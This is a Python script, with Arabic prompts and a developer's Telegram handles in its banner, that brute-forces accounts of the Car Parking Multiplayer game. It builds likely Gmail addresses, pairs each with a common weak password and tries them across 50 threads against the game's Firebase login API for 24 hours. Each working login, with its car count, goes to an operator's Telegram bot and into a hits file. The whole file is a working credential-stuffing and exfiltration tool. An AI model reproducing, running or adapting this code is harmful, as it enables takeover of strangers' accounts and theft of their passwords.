import urllib.request
import urllib.parse
import json
import random
import time
import sys
import os
import threading
import string

# ================== Statistics ==================
good = 0
bad = 0
total = 0
start_time = time.time()
lock = threading.Lock()

RUN_DURATION = 24 * 60 * 60  # يوم واحد
THREADS = 50

TOKEN = input('🎫 ايسكو يكلك حط توكنك: ')
CHAT_ID = input('📱 ايسكو يكلك حط ايديك: ')
os.system('cls' if os.name == 'nt' else 'clear')

# ================== Banner ==================
def print_banner():
    print("""
    ╔══════════════════════════════════════════════╗
    ║      🚗 Car Parking Checker Pro           ║
    ║     📌 Owner: ايسكو                         ║
    ║     👤 User: @jdbd_cx                       ║
    ║     📢 Channel: @jxbxnm2                    ║
    ╚══════════════════════════════════════════════╝
    """)

def format_time(seconds):
    seconds = int(seconds)
    h = seconds // 3600
    m = (seconds % 3600) // 60
    s = seconds % 60
    return f"{h:02d}:{m:02d}:{s:02d}"

def update_stats():
    elapsed = time.time() - start_time
    rate = total / elapsed if elapsed > 0 else 0
    remaining = max(0, RUN_DURATION - elapsed)
    print(f"\r\033[92m✅ Good: {good}\033[0m | \033[91m❌ Bad: {bad}\033[0m | \033[94m📊 Total: {total}\033[0m | \033[93m⚡ Speed: {rate:.1f}/s\033[0m | \033[95m⏳ الوقت المتبقي: {format_time(remaining)}\033[0m", end='')
    sys.stdout.flush()

# ================== HTTP Helper ==================
def http_post(url, json_data=None, headers=None, timeout=10):
    try:
        data = json.dumps(json_data).encode('utf-8') if json_data else None
        req = urllib.request.Request(url, data=data, method='POST')
        if headers:
            for k, v in headers.items():
                req.add_header(k, v)
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            body = resp.read().decode('utf-8', errors='ignore')
            return resp.status, body
    except urllib.error.HTTPError as e:
        try:
            body = e.read().decode('utf-8', errors='ignore')
        except:
            body = ''
        return e.code, body
    except:
        return 0, ''

def http_get(url, params=None, timeout=5):
    try:
        if params:
            url = url + '?' + urllib.parse.urlencode(params)
        req = urllib.request.Request(url, method='GET')
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode('utf-8', errors='ignore')
    except:
        return 0, ''

# ================== Car Count ==================
def get_car_count(id_token):
    car_count = 0
    try:
        url = "https://europe-west1-cp-multiplayer.cloudfunctions.net/GetAllCars2"
        headers = {
            "authorization": f"Bearer {id_token}",
            "content-type": "application/json",
            "user-agent": "CarParking/265 CFNetwork/3860.700.1 Darwin/25.6.0"
        }
        status, body = http_post(url, {"data": None}, headers, timeout=10)
        if status == 200:
            data = json.loads(body)
            if 'result' in data:
                cars_data = json.loads(data['result'])
                if isinstance(cars_data, list):
                    car_count = len(cars_data)
                elif isinstance(cars_data, dict):
                    car_count = len(cars_data.get('cars', []))
    except:
        pass
    return car_count

# ================== Send Telegram ==================
def send_to_telegram(email, password, car_count):
    global total
    with lock:
        total += 1

    message = f'''ايسكو جابلك حساب حبيبي 😎
━━━━━━━━━━━━━━━━━━
📧 الايميل: {email}
🔑 الباسورد: {password}
🚗 عدد السيارات: {car_count}
━━━━━━━━━━━━━━━━━━
✅ ايسكو
المطور @jdbd_cx
 قناة المطور @jxbxnm2'''

    print(f"\n{message}")

    try:
        http_get(f"https://api.telegram.org/bot{TOKEN}/sendMessage",
                 {'chat_id': CHAT_ID, 'text': message}, timeout=3)
    except:
        pass

    try:
        with open('Hits_carparking.txt', 'a', encoding='utf-8') as f:
            f.write(f'{email}:{password}:{car_count}\n')
    except:
        pass

# ================== Check Account ==================
def check_account(email, password):
    global good, bad
    try:
        login_url = "https://www.googleapis.com/identitytoolkit/v3/relyingparty/verifyPassword?key=AIzaSyBW1ZbMiUeDZHYUO2bY8Bfnf5rRgrQGPTM"
        login_payload = {
            "email": email,
            "password": password,
            "returnSecureToken": True,
            "clientType": "CLIENT_TYPE_IOS"
        }
        login_headers = {
            "User-Agent": "CarParking/265 CFNetwork/3860.700.1 Darwin/25.6.0",
            "Content-Type": "application/octet-stream",
            "X-Unity-Version": "2022.3.62f2"
        }

        status, body = http_post(login_url, login_payload, login_headers, timeout=10)

        if status == 200:
            res_json = json.loads(body)
            id_token = res_json.get('idToken')
            local_id = res_json.get('localId')
            if id_token and local_id:
                car_count = get_car_count(id_token)
                with lock:
                    good += 1
                send_to_telegram(email, password, car_count)
                update_stats()
                return True
        else:
            try:
                error_json = json.loads(body)
                error_msg = error_json.get('error', {}).get('message', '')
                if error_msg in ['EMAIL_NOT_FOUND', 'INVALID_PASSWORD', 'USER_DISABLED']:
                    with lock:
                        bad += 1
                        update_stats()
            except:
                pass
    except:
        pass
    return False

# ================== Credentials Generator ==================
FIRST_NAMES = ['john', 'mike', 'sara', 'ali', 'omar', 'lina', 'adam', 'huda', 'kareem', 'noor',
               'ahmed', 'mona', 'yousef', 'rana', 'khaled', 'dina', 'sami', 'lara', 'zaid', 'aya']

WORDS = ['cool', 'fast', 'dark', 'king', 'star', 'fire', 'wolf', 'lion', 'sky', 'pro',
         'hero', 'ghost', 'ninja', 'tiger', 'shadow', 'storm', 'blade', 'cyber', 'alpha', 'omega']

PASSWORDS = ['12345678', '123456789', 'password', '123456', '123123', '1234567',
             '00000000', '12345', 'qwerty', '1234567890']

def rand_str(n, chars=string.ascii_lowercase + string.digits):
    return ''.join(random.choices(chars, k=n))

def generate_credentials():
    pattern = random.randint(0, 3)
    if pattern == 0:
        name = random.choice(FIRST_NAMES) + rand_str(random.randint(1, 3), string.digits)
    elif pattern == 1:
        name = random.choice(FIRST_NAMES) + rand_str(random.randint(0, 2), string.digits)
    elif pattern == 2:
        name = random.choice(WORDS) + random.choice(['', '123', '2023', '2024'])
    else:
        name = 'user' + str(random.randint(1000, 9999))

    email = name + '@gmail.com'
    password = random.choice(PASSWORDS)
    return email, password

# ================== Worker ==================
def worker():
    while True:
        if time.time() - start_time >= RUN_DURATION:
            return
        email, password = generate_credentials()
        check_account(email, password)
        time.sleep(random.uniform(0.01, 0.05))

# ================== Main ==================
def main():
    print_banner()
    print("\033[94m🚀 Starting Car Parking Account Checker Pro...\033[0m")
    print("\033[93m⏱️  مدة التشغيل: يوم واحد (24 ساعة)\033[0m")
    print("━" * 50)

    threads = []
    for _ in range(THREADS):
        t = threading.Thread(target=worker, daemon=True)
        t.start()
        threads.append(t)

    try:
        while time.time() - start_time < RUN_DURATION:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n\033[91m🛑 Stopping...\033[0m")

    print("\n\033[93m⏰ انتهى الوقت المحدد - إيقاف البرنامج...\033[0m")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n\033[91m⏹️ Program stopped by user\033[0m")
    finally:
        print(f"\n\033[92m✅ Final Stats - Good: {good} | Bad: {bad} | Total: {total}\033[0m")
        print("\n👑 ايسكو | 👤 @jdbd_cx | 📢 @jxbxnm2")
